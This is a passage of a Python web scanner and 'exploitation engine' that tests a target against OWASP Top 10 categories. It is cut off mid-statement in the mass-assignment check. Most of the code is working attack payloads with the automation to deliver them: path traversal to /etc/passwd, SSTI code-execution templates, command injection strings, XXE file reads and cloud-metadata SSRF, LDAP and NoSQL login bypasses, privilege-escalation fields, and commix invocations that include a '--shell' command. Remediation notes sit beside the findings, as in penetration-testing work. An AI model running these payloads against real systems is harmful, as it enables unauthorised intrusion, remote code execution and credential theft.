"""
owasp_scan.py — OWASP Top 10 (2021) Full Scanner + Exploitation Engine
=======================================================================

Coverage:
  A01 Broken Access Control    — Path traversal, forced browsing, verb tampering, IDOR probe
  A02 Cryptographic Failures   — Sensitive data in transit, mixed content, cleartext creds
  A03 Injection                — SSTI, XXE, Command Injection, LDAP, NoSQL, HTML, XPath
  A04 Insecure Design          — Rate-limit bypass, mass assignment, business-logic probes
  A05 Security Misconfiguration— Exposed files (.env/.git/.DS_Store), HTTP TRACE, dir listing
  A06 Vulnerable Components    — JS lib versions (retire.js), nuclei CVE templates
  A07 Auth Failures            — JWT attacks (none/weak secret), brute-force no-lockout
  A08 Data Integrity Failures  — Missing SRI, insecure deserialization indicators
  A09 Logging Failures         — Verbose errors, debug stack traces, missing log headers
  A10 SSRF                     — Parameter + header SSRF, internal network probing

Exploitation (where applicable):
  - SSTI RCE payloads (Jinja2, Twig, FreeMarker, ERB, Spring EL)
  - Command Injection via commix
  - Path Traversal file reads
  - JWT algorithm confusion + alg:none bypass
  - SSRF internal service read
  - SQLi/XSS exploitation delegated to injection_tests + sqlmap/dalfox
  - Default credential brute-force delegated to default_creds

Tools (all free / open-source):
  commix    github.com/commixproject/commix     (command injection / exploitation)
  nuclei    github.com/projectdiscovery/nuclei   (CVE templates)
  retire    npm install -g retire               (JS library vulnerability checks)
  requests  pip install requests
"""

import base64
import json
import os
import re
import subprocess
import tempfile
import time
import urllib.parse
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from core.logger import WebBoxLogger
from core.scanner_engine import ScannerEngine

MODULE_NAME = 'owasp_scan'

_SESSION = requests.Session()
_SESSION.headers.update({
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
                  '(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/json,*/*',
})
_SESSION.verify = False

TIMEOUT = 8


# ═══════════════════════════════════════════════════════════════════════════════
# Entry Point
# ═══════════════════════════════════════════════════════════════════════════════

def run(target: str, engine: ScannerEngine, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    parsed   = urlparse(target if '://' in target else 'https://' + target)
    base_url = f'{parsed.scheme}://{parsed.netloc}'

    # Read optional cookie from config
    cookie_str = config.get('idor_cookie_a') or config.get('cookie', '')
    if cookie_str:
        for part in cookie_str.split(';'):
            part = part.strip()
            if '=' in part:
                k, v = part.split('=', 1)
                _SESSION.cookies.set(k.strip(), v.strip())

    logger.info(f'[owasp] Starting OWASP Top 10 scan on {base_url}')
    findings: List[Dict] = []

    # All available category runners (key = short code e.g. 'A01')
    all_runners = [
        ('A01', 'A01 Broken Access Control',     _scan_a01, base_url),
        ('A02', 'A02 Cryptographic Failures',    _scan_a02, base_url),
        ('A03', 'A03 Injection',                 _scan_a03, base_url),
        ('A04', 'A04 Insecure Design',           _scan_a04, base_url),
        ('A05', 'A05 Security Misconfiguration', _scan_a05, base_url),
        ('A06', 'A06 Vulnerable Components',     _scan_a06, base_url),
        ('A07', 'A07 Authentication Failures',   _scan_a07, base_url),
        ('A08', 'A08 Data Integrity Failures',   _scan_a08, base_url),
        ('A09', 'A09 Logging Failures',          _scan_a09, base_url),
        ('A10', 'A10 SSRF',                      _scan_a10, base_url),
    ]

    # Filter to user-selected categories (empty list = run all)
    selected_cats = config.get('owasp_categories', [])
    if selected_cats:
        runners = [(code, label, fn, url) for code, label, fn, url in all_runners if code in selected_cats]
        logger.info(f'[owasp] Running selected categories: {", ".join(selected_cats)}')
    else:
        runners = all_runners
        logger.info('[owasp] Running all 10 categories')

    for code, label, fn, url in runners:
        logger.info(f'[owasp] ── {label}')
        try:
            found = fn(url, logger, config)
            for f in found:
                f.setdefault('owasp_category', label)
                logger.finding(f['severity'], f'[{label}] {f["title"]}', f['description'])
            findings.extend(found)
            logger.info(f'[owasp] {label}: {len(found)} finding(s)')
        except Exception as e:
            logger.warning(f'[owasp] {label} error: {e}')

    logger.info(f'[owasp] Complete — {len(findings)} total finding(s)')
    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A01 — Broken Access Control
# ═══════════════════════════════════════════════════════════════════════════════

# Path traversal sequences
_TRAVERSAL_PAYLOADS = [
    '../../../etc/passwd',
    '..%2F..%2F..%2Fetc%2Fpasswd',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '..%252f..%252f..%252fetc%252fpasswd',
    '../../../windows/win.ini',
    '../../../boot.ini',
    '/etc/passwd%00',
]

_ADMIN_PATHS = [
    '/admin', '/admin/', '/admin/dashboard', '/admin/login',
    '/administrator', '/administrator/login',
    '/manage', '/management', '/manager',
    '/panel', '/control', '/controlpanel', '/cp',
    '/superuser', '/root', '/sysadmin',
    '/api/admin', '/api/v1/admin', '/api/users',
    '/dashboard', '/internal', '/private',
    '/console', '/actuator', '/actuator/env', '/actuator/heapdump',
    '/debug', '/.well-known/admin',
]

_SENSITIVE_PATHS = [
    '/api/users', '/api/user/1', '/api/accounts', '/api/orders',
    '/api/v1/users', '/api/v2/users', '/api/profile',
    '/user/1', '/user/2', '/users/1',
    '/account/1', '/orders/1', '/invoice/1',
]


def _scan_a01(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    custom = config.get('owasp_payloads', {})

    # Merge default + custom payloads (custom always appended after defaults)
    traversal_payloads = _TRAVERSAL_PAYLOADS + [p for p in custom.get('A01', []) if p.strip()]
    admin_paths        = _ADMIN_PATHS        + [p for p in custom.get('A01_paths', []) if p.strip()]

    # ── Path Traversal ────────────────────────────────────────────────────────
    logger.info(f'[owasp/A01] Testing path traversal ({len(traversal_payloads)} payloads)')
    traversal_params = ['file', 'path', 'page', 'include', 'doc', 'document',
                        'template', 'load', 'read', 'filename', 'filepath']

    # Try to find parameterized URLs on the homepage
    try:
        resp = _SESSION.get(base_url, timeout=TIMEOUT)
        param_urls = re.findall(r'href=["\']([^"\']*\?[^"\']+)["\']', resp.text)[:10]
    except Exception:
        param_urls = []

    for payload in traversal_payloads:
        # Test in common params
        for param in traversal_params[:4]:
            test_url = f'{base_url}/?{param}={payload}'
            try:
                r = _SESSION.get(test_url, timeout=TIMEOUT)
                if _is_traversal_success(r.text):
                    findings.append(_finding(
                        severity='critical',
                        title=f'Path Traversal — /etc/passwd readable via ?{param}=',
                        desc=(f'URL: {test_url}\n'
                              f'Payload: {payload}\n'
                              f'Evidence: /etc/passwd content found in response\n'
                              f'Exploit: curl "{test_url}"'),
                        extra={'payload': payload, 'param': param,
                               'exploit_cmd': f'curl -sk "{test_url}"'},
                        remediation='Sanitize all file path inputs. Use allowlists for permitted files. '
                                    'Resolve paths and verify they remain within the allowed directory.',
                    ))
                    break
            except Exception:
                pass

    # ── Forced Browsing (Admin Panel Access) ──────────────────────────────────
    logger.info(f'[owasp/A01] Testing forced browsing ({len(admin_paths)} paths)')
    for path in admin_paths:
        url = base_url.rstrip('/') + path
        try:
            r = _SESSION.get(url, timeout=TIMEOUT, allow_redirects=True)
            if r.status_code == 200 and len(r.content) > 100:
                ct = r.headers.get('Content-Type', '')
                if any(kw in r.text.lower() for kw in ('admin', 'dashboard', 'manage', 'panel', 'console')):
                    findings.append(_finding(
                        severity='high',
                        title=f'Forced Browsing — Admin interface exposed: {path}',
                        desc=(f'URL: {url}\nHTTP 200 — Admin panel accessible without authentication\n'
                              f'Content-Type: {ct}'),
                        remediation='Restrict admin interfaces to authorized IPs or VPN. '
                                    'Enforce authentication on ALL admin routes.',
                    ))
        except Exception:
            pass

    # ── HTTP Verb Tampering ───────────────────────────────────────────────────
    logger.info('[owasp/A01] Testing HTTP verb tampering')
    test_paths = ['/admin', '/api/users', '/user/1', '/profile']
    for path in test_paths:
        url = base_url.rstrip('/') + path
        try:
            get_r  = _SESSION.get(url, timeout=TIMEOUT)
            if get_r.status_code == 403:
                for method in ('HEAD', 'POST', 'PUT', 'OPTIONS', 'PATCH', 'INVENTED'):
                    try:
                        alt_r = _SESSION.request(method, url, timeout=TIMEOUT)
                        if alt_r.status_code == 200:
                            findings.append(_finding(
                                severity='high',
                                title=f'HTTP Verb Tampering — {method} bypasses 403 on {path}',
                                desc=(f'GET {url} → 403\n{method} {url} → 200\n'
                                      f'Exploit: curl -X {method} "{url}"'),
                                extra={'exploit_cmd': f'curl -X {method} -sk "{url}"'},
                                remediation='Enforce access control at the resource level, not the HTTP method level.',
                            ))
                            break
                    except Exception:
                        pass
        except Exception:
            pass

    # ── Unauthenticated API Object Access ─────────────────────────────────────
    for path in _SENSITIVE_PATHS:
        url = base_url.rstrip('/') + path
        try:
            r = _SESSION.get(url, timeout=TIMEOUT)
            if r.status_code == 200:
                ct = r.headers.get('Content-Type', '')
                if 'json' in ct and len(r.content) > 50:
                    findings.append(_finding(
                        severity='high',
                        title=f'Broken Access Control — Unauthenticated data access: {path}',
                        desc=(f'URL: {url}\nHTTP 200 with JSON data — no authentication required\n'
                              f'Response excerpt: {r.text[:200]}'),
                        remediation='Require authentication tokens on all data endpoints. '
                                    'Never expose object collections without auth checks.',
                    ))
        except Exception:
            pass

    return findings


def _is_traversal_success(body: str) -> bool:
    indicators = [
        'root:x:0:', 'root:*:0:', '/bin/bash', '/bin/sh',
        '[boot loader]', '[operating systems]',
        'for 16-bit app support',
    ]
    return any(ind in body for ind in indicators)


# ═══════════════════════════════════════════════════════════════════════════════
# A02 — Cryptographic Failures
# ═══════════════════════════════════════════════════════════════════════════════

def _scan_a02(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    parsed = urlparse(base_url)

    # ── Sensitive data in URL ─────────────────────────────────────────────────
    logger.info('[owasp/A02] Testing for cleartext credentials / sensitive data')
    sensitive_url_params = [
        'password', 'passwd', 'pwd', 'pass', 'secret', 'token', 'api_key',
        'apikey', 'api_secret', 'auth', 'credential', 'ssn', 'credit_card',
    ]
    # Check if any homepage links contain sensitive params
    try:
        resp = _SESSION.get(base_url, timeout=TIMEOUT)
        all_links = re.findall(r'href=["\']([^"\']+)["\']', resp.text)
        for link in all_links[:50]:
            for param in sensitive_url_params:
                if f'{param}=' in link.lower():
                    findings.append(_finding(
                        severity='high',
                        title=f'Cryptographic Failure — Sensitive param "{param}" in URL',
                        desc=f'URL contains sensitive parameter in cleartext: {link[:200]}\n'
                             f'This exposes credentials in browser history, server logs, and referrer headers.',
                        remediation='Never transmit sensitive data in URL query strings. '
                                    'Use POST requests with encrypted body for credentials.',
                    ))
    except Exception:
        pass

    # ── HTTP (non-HTTPS) site ─────────────────────────────────────────────────
    if parsed.scheme == 'http':
        findings.append(_finding(
            severity='high',
            title='Cryptographic Failure — Site runs on HTTP (no TLS)',
            desc=f'Base URL uses HTTP: {base_url}\n'
                 'All data transmitted in cleartext — passwords, tokens, cookies all exposed.',
            remediation='Enable HTTPS with a valid TLS certificate. '
                        'Redirect all HTTP traffic to HTTPS. Use HSTS.',
        ))

    # ── Mixed content ─────────────────────────────────────────────────────────
    if parsed.scheme == 'https':
        try:
            resp = _SESSION.get(base_url, timeout=TIMEOUT)
            http_resources = re.findall(r'(?:src|href|action)=["\']http://[^"\']+["\']', resp.text)
            if http_resources:
                findings.append(_finding(
                    severity='medium',
                    title=f'Cryptographic Failure — Mixed content ({len(http_resources)} HTTP resources on HTTPS page)',
                    desc=f'HTTPS page loads HTTP resources:\n' + '\n'.join(http_resources[:5]),
                    remediation='Serve all assets over HTTPS. Update all src/href/action attributes to use https://.',
                ))
        except Exception:
            pass

    # ── Cookies without Secure flag ───────────────────────────────────────────
    try:
        resp = _SESSION.get(base_url, timeout=TIMEOUT)
        for cookie in resp.cookies:
            if not cookie.secure and parsed.scheme == 'https':
                findings.append(_finding(
                    severity='medium',
                    title=f'Cryptographic Failure — Cookie "{cookie.name}" missing Secure flag',
                    desc=f'Cookie "{cookie.name}" can be transmitted over HTTP, exposing session.',
                    remediation='Set the Secure flag on all cookies when using HTTPS.',
                ))
    except Exception:
        pass

    # ── Sensitive data in response bodies ─────────────────────────────────────
    sensitive_paths = [
        '/.env', '/config.json', '/config.php', '/settings.json',
        '/appsettings.json', '/web.config', '/credentials.json',
        '/secrets.json', '/database.yml', '/application.properties',
    ]
    for path in sensitive_paths:
        url = base_url.rstrip('/') + path
        try:
            r = _SESSION.get(url, timeout=TIMEOUT)
            if r.status_code == 200 and any(
                kw in r.text.lower() for kw in ('password', 'secret', 'key', 'token', 'db_pass')
            ):
                findings.append(_finding(
                    severity='critical',
                    title=f'Cryptographic Failure — Credentials file exposed: {path}',
                    desc=f'URL: {url}\nHTTP 200 — File contains sensitive credential data\n'
                         f'Excerpt: {r.text[:300]}',
                    extra={'exploit_cmd': f'curl -sk "{url}"'},
                    remediation='Remove all configuration files from web root. '
                                'Store secrets in environment variables or secret vaults.',
                ))
        except Exception:
            pass

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A03 — Injection (SSTI, XXE, Command Injection, LDAP, NoSQL, HTML)
# ═══════════════════════════════════════════════════════════════════════════════

# SSTI payloads: each tuple is (payload, expected_result_pattern, engine_name)
_SSTI_PAYLOADS: List[Tuple[str, str, str]] = [
    ('{{7*7}}',          '49',   'Jinja2/Twig'),
    ('${7*7}',           '49',   'FreeMarker/Spring EL'),
    ('#{7*7}',           '49',   'Ruby/Pebble'),
    ('<%= 7*7 %>',       '49',   'ERB/EJS'),
    ('*{7*7}',           '49',   'Spring SpEL'),
    ('{{7*\'7\'}}',      '7777777', 'Jinja2'),
    ('{7*7}',            '49',   'Smarty'),
    ('${foobar}',        'FreeMarkerException', 'FreeMarker error'),
    ('{{config}}',       'SECRET', 'Jinja2 Flask config leak'),
]

_SSTI_EXPLOIT_PAYLOADS: Dict[str, str] = {
    'Jinja2': "{{''.__class__.__mro__[1].__subclasses__()[407]('id',shell=True,stdout=-1).communicate()[0].decode()}}",
    'Jinja2_flask': "{{config.items()}}",
    'FreeMarker': '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
    'ERB': '<%= `id` %>',
}

# Command injection payloads (time-based + output-based)
_CMDI_PAYLOADS = [
    (';id',                 re.compile(r'uid=\d+\(.*?\) gid=\d+')),
    ('|id',                 re.compile(r'uid=\d+\(.*?\) gid=\d+')),
    ('`id`',                re.compile(r'uid=\d+\(.*?\) gid=\d+')),
    ('$(id)',               re.compile(r'uid=\d+\(.*?\) gid=\d+')),
    (';whoami',             re.compile(r'root|www-data|apache|nginx')),
    ('|whoami',             re.compile(r'root|www-data|apache|nginx')),
    ('\n/usr/bin/id',       re.compile(r'uid=\d+')),
    (';sleep 5',            None),   # time-based
    ('& ping -c 5 127.0.0.1 &', None),
]

# XXE payloads
_XXE_PAYLOAD_FILE = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>'''

_XXE_PAYLOAD_SSRF = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<foo>&xxe;</foo>'''

# LDAP injection payloads
_LDAP_PAYLOADS = ['*)(uid=*))(|(uid=*', 'admin)(&)', '*', '*(|(mail=*))', '*)(objectClass=*']

# NoSQL injection payloads (MongoDB)
_NOSQL_PAYLOADS = [
    {'$gt': ''},
    {'$ne': 'invalid'},
    {'$regex': '.*'},
    {'$where': 'this.username == this.username'},
]


def _scan_a03(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    custom = config.get('owasp_payloads', {})

    # Merge custom SSTI payloads — format: "payload::expected::engine"  OR just "payload"
    for raw in custom.get('A03_ssti', []):
        raw = raw.strip()
        if not raw:
            continue
        parts = raw.split('::')
        payload = parts[0]
        expected = parts[1] if len(parts) > 1 else '49'
        engine   = parts[2] if len(parts) > 2 else 'Custom'
        _SSTI_PAYLOADS.append((payload, expected, engine))

    # Merge custom command injection payloads — format: "payload"  (output match via uid regex)
    for raw in custom.get('A03_cmdi', []):
        raw = raw.strip()
        if raw:
            _CMDI_PAYLOADS.append((raw, re.compile(r'uid=\d+|root|www-data')))

    # ── SSTI Detection + Exploitation ────────────────────────────────────────
    logger.info(f'[owasp/A03] Testing SSTI ({len(_SSTI_PAYLOADS)} payloads)')
    findings.extend(_test_ssti(base_url, logger))

    # ── XXE Detection ────────────────────────────────────────────────────────
    logger.info('[owasp/A03] Testing XML External Entity (XXE)')
    findings.extend(_test_xxe(base_url, logger))

    # ── Command Injection ────────────────────────────────────────────────────
    logger.info('[owasp/A03] Testing Command Injection via commix')
    findings.extend(_test_cmdi(base_url, logger, config))

    # ── LDAP Injection ───────────────────────────────────────────────────────
    logger.info('[owasp/A03] Testing LDAP Injection')
    findings.extend(_test_ldap(base_url, logger))

    # ── NoSQL Injection ──────────────────────────────────────────────────────
    logger.info('[owasp/A03] Testing NoSQL Injection')
    findings.extend(_test_nosql(base_url, logger))

    # ── HTML Injection ───────────────────────────────────────────────────────
    logger.info('[owasp/A03] Testing HTML Injection')
    findings.extend(_test_html_injection(base_url, logger))

    return findings


def _test_ssti(base_url: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    test_params = ['name', 'q', 'search', 'template', 'message', 'text',
                   'content', 'title', 'username', 'email', 'lang', 'url']

    # Collect parameterized URLs from homepage
    parameterized_urls = _collect_param_urls(base_url)

    def _try_ssti_on_url(url: str, param: str, payload: str, expected: str, engine: str):
        """Inject SSTI payload into a URL parameter."""
        try:
            parsed = urlparse(url)
            qs = parse_qs(parsed.query, keep_blank_values=True)
            qs[param] = [payload]
            test_url = url.split('?')[0] + '?' + urlencode({k: v[0] for k, v in qs.items()})
            r = _SESSION.get(test_url, timeout=TIMEOUT)
            if expected in r.text:
                return test_url
        except Exception:
            pass
        return None

    # Test discovered parameterized URLs
    for url in parameterized_urls[:10]:
        parsed = urlparse(url)
        for param_name in parse_qs(parsed.query).keys():
            for payload, expected, engine in _SSTI_PAYLOADS[:4]:
                hit = _try_ssti_on_url(url, param_name, payload, expected, engine)
                if hit:
                    # Attempt exploitation
                    exploit_result = _exploit_ssti(hit, param_name, engine, logger)
                    severity = 'critical' if exploit_result else 'high'
                    findings.append(_finding(
                        severity=severity,
                        title=f'SSTI — {engine} template injection in ?{param_name}=',
                        desc=(f'URL: {hit}\nPayload: {payload} → Response contained: {expected}\n'
                              f'Engine: {engine}\n'
                              + (f'EXPLOITATION RESULT:\n{exploit_result}' if exploit_result else
                                 'Exploitation attempt failed (sandbox/no RCE available)')),
                        extra={
                            'payload': payload, 'engine': engine, 'param': param_name,
                            'exploit_result': exploit_result,
                            'exploit_cmd': f'curl -sk "{hit}"',
                        },
                        remediation='Never render user input as template code. '
                                    'Use sandboxed template rendering with strict allowlists. '
                                    'Pass user data as template variables, not template source.',
                    ))
                    break

    # Also probe common endpoints with SSTI params
    for param in test_params[:6]:
        for payload, expected, engine in _SSTI_PAYLOADS[:3]:
            test_url = f'{base_url}/?{param}={urllib.parse.quote(payload)}'
            try:
                r = _SESSION.get(test_url, timeout=TIMEOUT)
                if expected in r.text and payload not in r.text:
                    findings.append(_finding(
                        severity='critical',
                        title=f'SSTI — {engine} injection via ?{param}=',
                        desc=(f'URL: {test_url}\nPayload: {payload} evaluated to: {expected}'),
                        extra={'payload': payload, 'engine': engine},
                        remediation='Never render user input as template code.',
                    ))
                    break
            except Exception:
                pass

    return findings


def _exploit_ssti(url: str, param: str, engine: str, logger: WebBoxLogger) -> Optional[str]:
    """Attempt SSTI exploitation — run `id` command via template injection."""
    exploit_map = {
        'Jinja2': "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        'Jinja2/Twig': "{{7*'7'}}",
        'FreeMarker/Spring EL': '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
        'ERB/EJS': '<%= `id` %>',
    }
    payload = exploit_map.get(engine, "{{config}}")
    try:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query, keep_blank_values=True)
        qs[param] = [payload]
        test_url = url.split('?')[0] + '?' + urlencode({k: v[0] for k, v in qs.items()})
        r = _SESSION.get(test_url, timeout=TIMEOUT)
        uid_match = re.search(r'uid=\d+\([^)]+\)', r.text)
        if uid_match:
            return uid_match.group(0)
        if 'root' in r.text or 'www-data' in r.text:
            return r.text[:200]
    except Exception:
        pass
    return None


def _test_xxe(base_url: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    xml_endpoints = [
        '/api', '/xml', '/soap', '/service', '/upload',
        '/api/v1', '/api/v2', '/parse', '/import',
    ]
    headers_xml = {'Content-Type': 'application/xml'}
    headers_soap = {
        'Content-Type': 'text/xml; charset=utf-8',
        'SOAPAction': '""',
    }

    for path in xml_endpoints:
        url = base_url.rstrip('/') + path
        try:
            # Try POST with XXE payload
            r = _SESSION.post(url, data=_XXE_PAYLOAD_FILE,
                              headers=headers_xml, timeout=TIMEOUT)
            if _is_traversal_success(r.text) or 'root:' in r.text:
                findings.append(_finding(
                    severity='critical',
                    title=f'XXE — External entity reads /etc/passwd via {path}',
                    desc=(f'URL: {url}\nPOST with XXE payload succeeded\n'
                          f'Response contains /etc/passwd content\n'
                          f'Evidence: {r.text[:300]}'),
                    extra={
                        'exploit_cmd': f'curl -sk -X POST -H "Content-Type: application/xml" '
                                       f'-d \'<XXE PAYLOAD>\' "{url}"',
                    },
                    remediation='Disable XML external entity processing in your XML parser. '
                                'Use JAXP with XXE protection, or switch to JSON.',
                ))
            # Check for SSRF via XXE (AWS metadata)
            r2 = _SESSION.post(url, data=_XXE_PAYLOAD_SSRF,
                               headers=headers_xml, timeout=TIMEOUT)
            if 'ami-id' in r2.text or 'instance-type' in r2.text:
                findings.append(_finding(
                    severity='critical',
                    title=f'XXE + SSRF — AWS metadata readable via XXE at {path}',
                    desc=f'URL: {url}\nXXE with SSRF payload read AWS EC2 metadata\n'
                         f'Evidence: {r2.text[:200]}',
                    remediation='Disable XML external entity processing. '
                                'Block outbound requests from XML parser.',
                ))
        except Exception:
            pass

    return findings


def _test_cmdi(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []

    # ─ Quick Python-native detection first ────────────────────────────────────
    test_params = ['ip', 'host', 'cmd', 'exec', 'command', 'ping', 'lookup',
                   'query', 'url', 'domain', 'target', 'address', 'input']
    parameterized_urls = _collect_param_urls(base_url)

    for url in parameterized_urls[:8]:
        parsed = urlparse(url)
        for param in parse_qs(parsed.query).keys():
            for payload, pattern in _CMDI_PAYLOADS[:5]:
                if pattern is None:
                    continue
                try:
                    qs = parse_qs(parsed.query, keep_blank_values=True)
                    qs[param] = ['127.0.0.1' + payload]
                    test_url = url.split('?')[0] + '?' + urlencode({k: v[0] for k, v in qs.items()})
                    r = _SESSION.get(test_url, timeout=TIMEOUT + 2)
                    if pattern.search(r.text):
                        findings.append(_finding(
                            severity='critical',
                            title=f'Command Injection — OS command executed via ?{param}=',
                            desc=(f'URL: {test_url}\nPayload: {payload}\n'
                                  f'Evidence: {r.text[:300]}'),
                            extra={'exploit_cmd': f'curl -sk "{test_url}"'},
                            remediation='Never pass user input to shell commands. '
                                        'Use parameterized APIs instead of shell. '
                                        'Sanitize with allowlists if shell is unavoidable.',
                        ))
                        break
                except Exception:
                    pass

    # ─ commix for deeper exploitation ─────────────────────────────────────────
    if not parameterized_urls:
        return findings

    target_url = list(parameterized_urls)[0]
    try:
        result = subprocess.run(
            ['commix', '--url', target_url, '--batch',
             '--level=2', '--output-dir=/tmp/commix_owasp',
             '--random-agent'],
            capture_output=True, text=True, timeout=120
        )
        output = result.stdout + result.stderr
        if any(kw in output.lower() for kw in ('vulnerable', 'injected', 'rce', 'shell')):
            findings.append(_finding(
                severity='critical',
                title=f'Command Injection (commix) — RCE confirmed',
                desc=f'commix confirmed command injection/RCE:\n{output[:500]}',
                extra={'tool': 'commix', 'exploit_cmd': f'commix --url "{target_url}" --shell'},
                remediation='Never pass user input to system shell commands.',
            ))
    except FileNotFoundError:
        logger.warning('[owasp/A03] commix not found — '
                       'install: pip install commix  OR  apt install commix')
    except subprocess.TimeoutExpired:
        logger.warning('[owasp/A03] commix timed out')
    except Exception as e:
        logger.warning(f'[owasp/A03] commix error: {e}')

    return findings


def _test_ldap(base_url: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    login_paths = ['/login', '/signin', '/auth', '/ldap/login', '/user/login']
    for path in login_paths:
        url = base_url.rstrip('/') + path
        for payload in _LDAP_PAYLOADS[:3]:
            try:
                r = _SESSION.post(url, data={
                    'username': payload, 'password': 'any',
                    'user': payload, 'pass': 'any',
                }, timeout=TIMEOUT)
                if r.status_code == 200 and any(
                    kw in r.text.lower() for kw in ('welcome', 'dashboard', 'logout', 'success')
                ):
                    findings.append(_finding(
                        severity='critical',
                        title=f'LDAP Injection — Authentication bypass via {path}',
                        desc=f'URL: {url}\nUsername payload: {payload}\n'
                             'LDAP injection bypassed authentication.',
                        remediation='Use parameterized LDAP queries. '
                                    'Escape all special characters in LDAP filters.',
                    ))
                    break
            except Exception:
                pass
    return findings


def _test_nosql(base_url: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    api_paths = ['/api/login', '/api/auth', '/login', '/api/users',
                 '/api/v1/login', '/api/v1/auth']
    for path in api_paths:
        url = base_url.rstrip('/') + path
        for payload_obj in _NOSQL_PAYLOADS:
            try:
                # JSON payload with NoSQL operator
                r = _SESSION.post(url, json={
                    'username': {'$gt': ''},
                    'password': {'$gt': ''},
                }, headers={'Content-Type': 'application/json'}, timeout=TIMEOUT)
                if r.status_code == 200:
                    body = r.text.lower()
                    if any(kw in body for kw in ('token', 'success', 'user', 'data')):
                        findings.append(_finding(
                            severity='critical',
                            title=f'NoSQL Injection — MongoDB operator bypass at {path}',
                            desc=(f'URL: {url}\n'
                                  f'Payload: {{username: {{$gt: ""}}, password: {{$gt: ""}}}}\n'
                                  f'HTTP 200 — Authentication bypassed\n'
                                  f'Response: {r.text[:200]}'),
                            extra={'exploit_cmd': f'curl -sk -X POST -H "Content-Type: application/json" '
                                                  f'-d \'{{"username":{{"$gt":""}},"password":{{"$gt":""}}}}\' "{url}"'},
                            remediation='Sanitize and validate all MongoDB query inputs. '
                                        'Use allowlists for acceptable query operators. '
                                        'Use ODMs that prevent operator injection.',
                        ))
                        break
            except Exception:
                pass
    return findings


def _test_html_injection(base_url: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    payload = '<h1>INJECTED-WEBBOX</h1>'
    params  = ['name', 'q', 'search', 'msg', 'message', 'comment', 'text']
    urls    = _collect_param_urls(base_url)

    for url in list(urls)[:5]:
        parsed = urlparse(url)
        for param in list(parse_qs(parsed.query).keys())[:3]:
            try:
                qs = parse_qs(parsed.query, keep_blank_values=True)
                qs[param] = [payload]
                test_url = url.split('?')[0] + '?' + urlencode({k: v[0] for k, v in qs.items()})
                r = _SESSION.get(test_url, timeout=TIMEOUT)
                if 'INJECTED-WEBBOX' in r.text and '<h1>' in r.text:
                    findings.append(_finding(
                        severity='medium',
                        title=f'HTML Injection — Unescaped HTML rendered via ?{param}=',
                        desc=f'URL: {test_url}\nPayload: {payload}\n'
                             'Server rendered raw HTML tag — possible XSS stepping stone.',
                        remediation='Encode all user input before rendering in HTML. '
                                    'Use context-aware output encoding.',
                    ))
                    break
            except Exception:
                pass

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A04 — Insecure Design
# ═══════════════════════════════════════════════════════════════════════════════

def _scan_a04(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []

    # ── Rate limiting / brute-force protection ───────────────────────────────
    logger.info('[owasp/A04] Testing rate limiting on login endpoint')
    login_paths = ['/login', '/api/login', '/signin', '/auth', '/api/auth', '/api/v1/login']
    for path in login_paths:
        url = base_url.rstrip('/') + path
        try:
            statuses = []
            for i in range(12):
                r = _SESSION.post(url, data={
                    'username': f'test_{i}@test.com',
                    'password': 'wrongpassword123',
                }, timeout=TIMEOUT)
                statuses.append(r.status_code)
                time.sleep(0.1)

            # No rate limit if all responses are identical and no 429
            unique = set(statuses)
            if 429 not in unique and 200 in unique:
                findings.append(_finding(
                    severity='high',
                    title=f'Insecure Design — No rate limiting on {path} (brute-force possible)',
                    desc=(f'URL: {url}\n'
                          f'Sent 12 rapid login attempts — no 429 Too Many Requests returned\n'
                          f'Response codes: {statuses}\n'
                          'Application does not protect against credential brute-forcing.'),
                    remediation='Implement rate limiting (e.g. 5 attempts per minute per IP). '
                                'Add account lockout or CAPTCHA after repeated failures. '
                                'Use exponential backoff.',
                ))
                break
        except Exception:
            pass

    # ── Mass assignment ───────────────────────────────────────────────────────
    logger.info('[owasp/A04] Testing mass assignment')
    api_paths = ['/api/users', '/api/profile', '/api/user/update', '/api/register']
    mass_assign_fields = {
        'role': 'admin', 'is_admin': True, 'isAdmin': True,
        'admin': True, 'privilege': 'admin', 'user_type': 'admin',
        'balance': 99999, 'credits': 99999, 'verified': True,
    }
    for path in api_paths:
        url = base_url.rstrip('/') + path
        for field, val in mass_assign_fields.items():
            try:
                r = _SESSION.put(url, json={field: val},
                                 headers={'Content-Type': 'application/json'}, timeout=TIMEOUT)
                if r.status_code in (200, 201):
                    resp_body = r.text.lower()
                    if field.lower() in resp_body or str(val).lower() in resp_body:
                        findings.append(_finding(
                            severity='high',
                            title=f'Insecure Design — Mass assignment: field "{field}" accepted at {path}',
                            desc=(f'URL: {url}\nPUT {{{field}: {val}}} → HTTP {r.status_code}\n'
